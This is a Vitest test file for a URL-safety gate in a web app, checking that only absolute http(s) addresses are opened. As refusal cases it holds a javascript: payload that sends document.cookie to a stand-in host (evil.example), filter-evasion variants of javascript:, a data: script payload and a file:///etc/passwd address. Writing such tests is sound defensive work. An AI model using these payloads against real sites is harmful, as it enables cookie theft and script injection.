// SPDX-License-Identifier: MIT
// @vitest-environment jsdom
import { afterEach, describe, expect, it, vi } from "vitest";
import { browserHost } from "../../src/browserHost.js";
import { openSafeUrl, safeNavigationUrl } from "../../src/helpers/safeNavigation.js";

// What the gate exists to stop: an address of this shape, navigated to, runs as script in the page's own origin.
const XSS = "javascript:fetch('https://evil.example/'+document.cookie)//";

// Always refused: every scheme that is not http(s), and anything that is not an absolute address.
const NEVER = [
  ["javascript:", XSS],
  ["mixed-case javascript:", "JaVaScRiPt:alert(1)//"],
  ["javascript: behind leading whitespace", "  javascript:alert(1)"],
  ["javascript: split by a tab (the URL parser strips it)", "java\tscript:alert(1)//"],
  ["javascript: split by a newline", "java\nscript:alert(1)//"],
  ["data:", "data:text/html,<script>alert(1)</script>"],
  ["vbscript:", "vbscript:msgbox(1)"],
  ["file:", "file:///etc/passwd"],
  ["blob:", "blob:https://docs.example/0b6e7a6e-0000-0000-0000-000000000000"],
  ["an app scheme", "notes://app.example/new"],
  ["protocol-relative", "//evil.example/page"],
  ["a relative path", "/folders"],
  ["a bare word", "page"],
  ["the empty string", ""],
  ["a bare https: with no host", "https:"],
  ["a malformed IPv6 host", "http://[::1"],
] as const;

describe("safeNavigationUrl", () => {
  it.each(NEVER)("refuses %s", (_, raw) => {
    expect(safeNavigationUrl(raw)).toBeNull();
    expect(safeNavigationUrl(raw)).toBeNull();
  });

  it.each([null, undefined, 42, {}, ["https://app.example/page"], new URL("https://app.example/page")])("refuses a non-string value (%s)", (raw) => {
    expect(safeNavigationUrl(raw)).toBeNull();
  });

  it.each([
    "https://app.example/page?a=1&b=2#part",
    "https://user:pass@app.example/page",
    "HTTPS://APP.EXAMPLE/page",
    "http://example.com/page",
    "http://127.0.0.1:8080/page",
    "http://[::1]:8080/page",
  ])("allows %s", (raw) => {
    expect(safeNavigationUrl(raw)).toBe(new URL(raw).href);
  });

  it("returns the parsed, normalized form rather than the raw string", () => {
    expect(safeNavigationUrl("  https://App.Example/page?x=1  ")).toBe("https://app.example/page?x=1");
  });

  it("allows plain http, which a link in a document may use", () => {
    expect(safeNavigationUrl("http://example.com/page")).toBe("http://example.com/page");
  });
});

describe("openSafeUrl", () => {
  afterEach(() => {
    vi.restoreAllMocks();
  });

  it("opens an allowed URL in a new tab with noopener and noreferrer", () => {
    const open = vi.spyOn(window, "open").mockReturnValue(null);
    expect(openSafeUrl(browserHost, "http://example.com/page")).toBe(true);
    expect(open).toHaveBeenCalledWith("http://example.com/page", "_blank", "noopener,noreferrer");
  });

  it("opens nothing for a refused URL", () => {
    const open = vi.spyOn(window, "open").mockReturnValue(null);
    expect(openSafeUrl(browserHost, XSS)).toBe(false);
    expect(openSafeUrl(browserHost, "data:text/html,x")).toBe(false);
    expect(open).not.toHaveBeenCalled();
  });

  it("hands the host the normalized address, and never a refused one", () => {
    const openLink = vi.fn();
    expect(openSafeUrl({ openLink }, "HTTP://Example.com/page")).toBe(true);
    expect(openLink.mock.calls).toEqual([["http://example.com/page"]]);
    for (const [, raw] of NEVER) {
      expect(openSafeUrl({ openLink }, raw)).toBe(false);
      expect(openSafeUrl({ openLink }, raw)).toBe(false);
    }
    expect(openLink).toHaveBeenCalledTimes(1);
  });
});

// The browser host checks again, so calling it directly cannot get past the gate either.
describe("browserHost, called directly", () => {
  afterEach(() => {
    vi.restoreAllMocks();
    vi.unstubAllGlobals();
  });

  it.each(NEVER)("opens nothing for %s", (_, raw) => {
    const open = vi.spyOn(window, "open").mockReturnValue(null);
    browserHost.openLink(raw);
    expect(open).not.toHaveBeenCalled();
  });

  it("opens a web address in a new tab that cannot reach back", () => {
    const open = vi.spyOn(window, "open").mockReturnValue(null);
    browserHost.openLink("https://app.example/page");
    expect(open).toHaveBeenCalledWith("https://app.example/page", "_blank", "noopener,noreferrer");
  });
});
